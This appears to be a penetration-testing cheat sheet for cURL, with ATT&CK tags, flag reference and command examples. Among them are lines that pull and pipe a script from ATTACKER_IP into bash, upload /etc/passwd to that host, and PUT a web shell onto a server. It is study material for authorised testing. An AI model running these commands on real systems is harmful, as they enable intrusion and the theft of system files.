---
tool: cURL
slug: curl
stages: [misc]
group: file-transfer
order: 60
targets: [windows, linux]
category: HTTP from the command line
platforms: [windows, linux]
services: [http, https]
ports: [80, 443, 8080, 8443]
tags: [curl, http, api, web, file-transfer, requests]
attack: [T1071.001, T1105]
summary: The Swiss-army HTTP client. Fetch a page, hit an API, replay a request through Burp, send an injection payload, download a tool or push loot back — all scriptable, all from one command. Ships on Linux and on Windows 10+ as curl.exe.
references:
  - curl documentation | https://curl.se/docs/
  - everything curl | https://everything.curl.dev/
---

## When to reach for it

Anything HTTP that you want repeatable or scriptable: enumerating an endpoint, testing an API, firing a crafted request a browser will not send cleanly, downloading a payload, or uploading captured files. It pairs naturally with [bash scripting](/cpts/#tool-bash-scripting) for loops and with [ffuf](/cpts/#tool-ffuf) once you know which request to fuzz.

## Key flags

- `-s` / `-sS`: silent (hide progress); `-sS` keeps errors visible.
- `-o file` / `-O`: save to a named file, or to the remote filename.
- `-L`: follow redirects; `-i` include response headers; `-I` headers only (HEAD).
- `-X METHOD`: set the method (`GET`, `POST`, `PUT`, `DELETE`…).
- `-d 'a=1&b=2'` / `--data-urlencode`: send a body (implies POST); `--data-urlencode` escapes for you.
- `-H 'Name: value'`: add a header (repeatable) — content type, auth token, custom host.
- `-F 'file=@/path'`: multipart upload; `-T file`: PUT a file.
- `-b 'k=v'` / `-c jar`: send cookies / save them to a jar.
- `-u user:pass`: HTTP basic auth; `-A 'agent'`: set the User-Agent.
- `-x http://127.0.0.1:8080`: route through a proxy (Burp); `-k`: ignore TLS cert errors.
- `-v`: verbose (full request/response); `-w '%{http_code}'`: print selected response metadata.

## Commands

GET a page (silent), follow redirects, show only the status code:

```bash
curl -s -L -o /dev/null -w "%{http_code}\n" http://HOST/
curl -sI http://HOST/            # response headers only (server, redirects)
```

POST form data and JSON, with a bearer token:

```bash
curl -s http://HOST/login -d 'user=admin&pass=admin'
curl -s http://HOST/api/v1/items -H 'Content-Type: application/json' -d '{"id":1}'
curl -s http://HOST/api/me -H 'Authorization: Bearer TOKEN'
```

Authenticate, carry cookies, and replay everything through Burp:

```bash
curl -s -u admin:admin http://HOST/panel
curl -s -c jar.txt -d 'user=a&pass=b' http://HOST/login && curl -s -b jar.txt http://HOST/dashboard
curl -s -x http://127.0.0.1:8080 -k http://HOST/            # proxy + ignore TLS
```

Download a tool or run one straight from memory; upload loot:

```bash
curl -s http://ATTACKER_IP:8000/linpeas.sh -o /tmp/lp.sh
curl -s http://ATTACKER_IP:8000/linpeas.sh | bash          # fileless
curl -s -X POST http://ATTACKER_IP:8000/upload -F 'files=@/etc/passwd'
```

Write a web shell to a server that allows the `PUT` method (WebDAV, or a file server's HTTP listener), then run it — see [web attacks](/cpts/#tool-web-attacks):

```bash
curl -k -X PUT --basic -u user:pass --data-binary @shell.php --path-as-is https://HOST/shell.php
```

## Workflow

1. Map the endpoint with `-sI` / `-s -L` to see status, redirects and server headers.
2. Reproduce the real request — copy it from the browser's **Copy as cURL**, then tweak headers, cookies and body.
3. Add `-x http://127.0.0.1:8080` to drive it through Burp when you want to inspect or tamper.
4. Use `-w`/`-o /dev/null` inside a bash loop to diff status or size across inputs (a poor man's fuzzer).
5. Hand the confirmed request to [ffuf](/cpts/#tool-ffuf) or [sqlmap](/cpts/#tool-sqlmap) to automate the heavy testing.

## Notes

`--data-urlencode` saves you from hand-escaping payloads with `&`, `=` or spaces. `-k` disables certificate checks — fine against a lab's self-signed cert, but it means no transport trust, so never rely on it for anything you are protecting. Piping a remote script straight into a shell (`curl ... | bash`) is quick but runs code you have not read; fetch to a file and look first unless you trust the source. On Windows call it as `curl.exe` (bare `curl` is a PowerShell alias for `Invoke-WebRequest`). For plain downloads in a non-interactive shell, [wget](/cpts/#tool-wget) is often simpler; for the full on/off-host transfer picture see [File transfer](/cpts/#tool-file-transfer).
